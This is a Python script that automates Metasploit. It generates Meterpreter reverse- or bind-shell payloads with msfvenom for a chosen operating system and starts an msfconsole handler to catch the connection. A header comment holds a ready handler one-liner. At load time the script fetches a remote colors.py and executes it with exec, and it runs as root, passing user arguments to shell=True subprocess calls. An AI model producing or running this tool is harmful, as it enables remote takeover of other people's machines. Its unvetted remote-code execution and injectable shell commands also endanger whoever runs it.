#msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST 10.0.0.5; 
# set LPORT 4444; exploit -j; "
import os
import subprocess
from platform import system
import argparse
import requests
import hashlib

def CheckColorsIntegrity(response):
    hardcoded_hash = "354532da2b6c9d1455dc3609090b06dfedbb041da211e0609b2e0b863b26444f"
    return hashlib.sha256(response.content).hexdigest()==hardcoded_hash

# load a custom debug file to RAM
url = "https://lahav-herman.github.io/py/colors.py"
response = requests.get(url)
response.raise_for_status()

if CheckColorsIntegrity(response):
    exec(compile(response.text,url,"exec"),globals())
else:
    raise SystemExit(f"[ERR] colors.py does not match hardcoded signature\n[WRN] Recompute the hash for the file")

payload_list = {
    "reverse":"reverse_tcp",#machine connects to me
    "bind":"bind_tcp" #i make the connection
}
os_list = {
    "windows":"windows",
    "linux":"linux",
    "mac":"osx"
}
architecture_list = ["x86","x64"]
# args
parser = argparse.ArgumentParser()
parser.add_argument("-lp","--listen-port",type=int,help="listen port address")
parser.add_argument("-tp","--target-port",type=int,help="recive port address")
parser.add_argument("-lh","--listen-host")
parser.add_argument("-th","--target-host")
parser.add_argument("-p","--payload",choices=payload_list, required=True)
parser.add_argument("-a","--architecture",choices=architecture_list)
parser.add_argument("-os","--operating-system",choices=os_list, required=True)
parser.add_argument("-o","--output-file",required=True)
parser.add_argument("-f","--format")
args = parser.parse_args()

# vars
listen_port = args.listen_port
target_port = args.target_port
listen_host = args.listen_host
target_host = args.target_host
payload = args.payload
architecture = args.architecture
target_os = args.operating_system
output_file = args.output_file
format = args.format
requirements = []

#add requirements for the setup in msfconsole for the "set" command
if listen_port:
    requirements.append("lp")
if target_port:
    requirements.append("tp")
if listen_host:
    requirements.append("lh")
if target_host:
    requirements.append("th")

# runtime checks
def RootPrivileges():
    return os.geteuid() == 0

def RunningLinux():
    return system().lower()=="linux"

# build payload used
def BuildPayload():
    if target_os == "windows" and architecture in (None, "x86"):
        arch_segment = ""           # x86 is default on win
    elif architecture:
        arch_segment = f"{architecture}/"
    else:
        arch_segment = ""
    return f"{target_os}/{arch_segment}meterpreter/{payload_list[payload]}"
    # "windows/x64/meterpreter/reverse_tcp"

def BuildMsfVenomCommand():
    base = f"msfvenom -p {BuildPayload()} "
    # add each instruction
    for req in requirements:
        if req == "lp":
            base+=f"LPORT={listen_port} "
        elif req == "tp":
            base+=f"RPORT={target_port} "
        elif req == "lh":
            base+=f"LHOST={listen_host} "
        elif req == "th":
            base+=f"RHOST={target_host} "
        else:
            raise SystemExit("impossible value in requirements[]")
        
    if format:
        base+=f"-f {format} "
        
    base+= f"-o {output_file}"

    return base

# build msfconsole command
def BuildMsfConsoleCommand():
    # base command, does not change exept for the payload
    base =  f"msfconsole -q -x 'use exploit/multi/handler;set PAYLOAD {BuildPayload()};"

    # add each instruction
    for req in requirements:
        if req == "lp":
            base+=f"set LPORT {listen_port};"
        elif req == "tp":
            base+=f"set RPORT {target_port};"
        elif req == "lh":
            base+=f"set LHOST {listen_host};"
        elif req == "th":
            base+=f"set RHOST {target_host};"
        else:
            raise SystemExit("impossible value in requirements[]")
        
    # run the exploit
    base+="exploit -j;'" 

    # return the command
    return base

# check if program ran     | check if has root  | check if ran in linux env
if __name__ == "__main__" and RunningLinux() and RootPrivileges():
    # implify the code with a vars
    msfconsole = BuildMsfConsoleCommand()
    msfvenom = BuildMsfVenomCommand()
    # exploit dir
    exploit_dir = "./exploit"
    #create dir
    subprocess.call(f"mkdir {exploit_dir}",shell=True)

    # create exploit
    subprocess.call(f"sudo {msfvenom}",shell=True,cwd=exploit_dir)
    #log where it is located
    print(f"{INFO} Exploit created at {exploit_dir}")

    # run exploit listener
    subprocess.call([f"sudo {msfconsole}"],shell=True)

elif RunningLinux() is False:
    print(f"{ERROR} Not on linux")
elif RootPrivileges() is False:
    print(f"{ERROR} Run this file with root privilages (sudo)")
else:
    print(f"{ERROR} Wrong file fam")
